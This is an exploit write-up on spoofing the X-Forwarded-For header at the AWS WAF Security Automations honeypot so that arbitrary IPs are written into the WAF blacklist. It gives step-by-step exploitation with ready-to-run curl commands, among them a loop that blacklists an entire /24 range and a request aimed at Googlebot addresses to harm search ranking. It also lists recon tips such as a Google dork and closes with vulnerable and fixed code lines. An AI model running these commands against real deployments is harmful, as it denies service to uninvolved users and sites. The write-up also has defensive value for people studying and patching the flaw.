# WAF Honeypot XFF Spoofing — IP Blacklist Poisoning DoS

## Overview

AWS WAF Security Automations deploys honeypot endpoints via API Gateway and Lambda to detect and auto-blacklist malicious bots. Lambda handler (`access-handler.py`) extracts client IP from first element of `X-Forwarded-For` header rather than the trusted gateway context field (`requestContext.identity.sourceIp`).

Reverse proxy prepends (not replaces) client-supplied XFF values → attacker's controlled value occupies position `[0]`. Any arbitrary IP can be injected into the WAF blacklist, enabling targeted DoS against specific users or mass DoS across entire IP ranges.

**Severity:** P2 High — enables DoS of arbitrary IPs via WAF blacklisting without authentication.

---

## Indicators of Vulnerability

- Application uses AWS WAF Security Automations (deployed via CloudFormation)
- `robots.txt` contains `Disallow` entry for `/administrator` or similar hidden paths
- Hidden endpoint redirects to `execute-api.*.amazonaws.com` URL
- Honeypot endpoint returns: `{"message": "[X.X.X.X] Thanks for the visit."}`
- Supplying `X-Forwarded-For: <arbitrary-ip>` causes response to reflect injected IP
- Victim IPs submitted via XFF result in CloudFront 403 responses for those IPs on main application

---

## Variant 1: Single-Target IP Blacklisting via XFF Injection

### Exploitation Methodology

1. **Discover honeypot endpoint.** Browse Caido sitemap or inspect `robots.txt` for disallowed paths (e.g., `/administrator`). Follow any redirect to identify API Gateway honeypot URL.
2. **Confirm baseline.** Send plain request; response reflects real source IP.
3. **Test XFF injection.** Add `X-Forwarded-For` with target IP. If reflected → Lambda reads from header, not request context → injected IP will be blacklisted.
4. **Verify blacklisting.** Access main application from victim IP; confirm 403 Forbidden from CloudFront.

### Example Requests and Responses

**Baseline (no XFF):**

```http
GET /ProdStage/administrator HTTP/1.1
Host: <id>.execute-api.eu-west-1.amazonaws.com
Connection: close
```

```json
{"message": "[203.0.113.42] Thanks for the visit."}
```

**XFF injection (targeting victim IP):**

```http
GET /ProdStage/administrator HTTP/1.1
Host: <id>.execute-api.eu-west-1.amazonaws.com
X-Forwarded-For: 198.51.100.10
Connection: close
```

```json
{"message": "[198.51.100.10] Thanks for the visit."}
```

**Victim verification (CloudFront 403):**

Access `https://target.example.com` from `198.51.100.10` → CloudFront 403 Forbidden confirms successful blacklisting.

---

## Variant 2: Mass IP Range DoS via Automated XFF Iteration

### Exploitation Methodology

Iterate over CIDR ranges, send one spoofed request per IP. Each request blacklists one IP. Enables:
- Blocking entire ISP or cloud-provider IP ranges
- Blocking search engine crawler IPs (Googlebot) to damage SEO
- Large-scale disruption affecting many unrelated legitimate users

### Example Requests and Responses

**Iterate over /24:**

```bash
for i in $(seq 1 254); do
    curl -s \
        -H "X-Forwarded-For: 198.51.100.${i}" \
        "https://<id>.execute-api.eu-west-1.amazonaws.com/ProdStage/administrator" \
        -o /dev/null
done
```

**Targeting crawler ranges (SEO impact):**

```bash
curl -s \
    -H "X-Forwarded-For: 66.249.64.1" \
    "https://<id>.execute-api.eu-west-1.amazonaws.com/ProdStage/administrator"
```

---

## Validation and Impact Demonstration

**CONFIRM**

```bash
# Check robots.txt for honeypot path hints
curl -s https://target.example.com/robots.txt | grep -i "disallow"

# Confirm XFF reflection
curl -s \
    -H "X-Forwarded-For: 1.2.3.4" \
    "https://<id>.execute-api.eu-west-1.amazonaws.com/ProdStage/administrator"
# Expected: {"message": "[1.2.3.4] Thanks for the visit."} — vulnerability confirmed
```

**EXPLOIT**

```bash
curl -s \
    -H "X-Forwarded-For: <victim-ip>" \
    "https://<id>.execute-api.eu-west-1.amazonaws.com/ProdStage/administrator"
# Response should reflect victim IP — now blacklisted
```

**POC**

```bash
# From victim IP (or proxy at that IP)
curl -v https://target.example.com/
# Expected: HTTP 403 Forbidden from CloudFront
```

---

## Vulnerable and Fixed Code Patterns

```python
# VULNERABLE — trusts first element of client-supplied XFF header
source_ip = event['headers']['X-Forwarded-For'].split(',')[0].strip()

# FIXED — reads IP from API Gateway request context (cannot be spoofed)
source_ip = event['requestContext']['identity']['sourceIp']
```

**Root cause:** Reverse proxy prepends (not replaces) client-supplied `X-Forwarded-For` → attacker-controlled IP at index `[0]`. Lambda blindly trusts this position.

---

## Key Takeaways

- Any honeypot or IP-reputation system reading client IP from `X-Forwarded-For` without validating against trusted source is vulnerable.
- Fix: always extract source IP from request context (`requestContext.identity.sourceIp` for API Gateway) rather than header that passes through proxies.
- Not limited to AWS — Lambda functions behind ALB, CloudFront, or any proxy that prepends (not replaces) XFF may exhibit same behavior.
- Honeypot endpoint commonly listed in `robots.txt` with `Disallow` — enumerate `robots.txt` during recon.
- Discovery: search Caido sitemap for `execute-api` endpoints; Google dork `execute-api "Thanks for the visit"`; review `awslabs/aws-waf-security-automations` GitHub repo (`access-handler.py`).
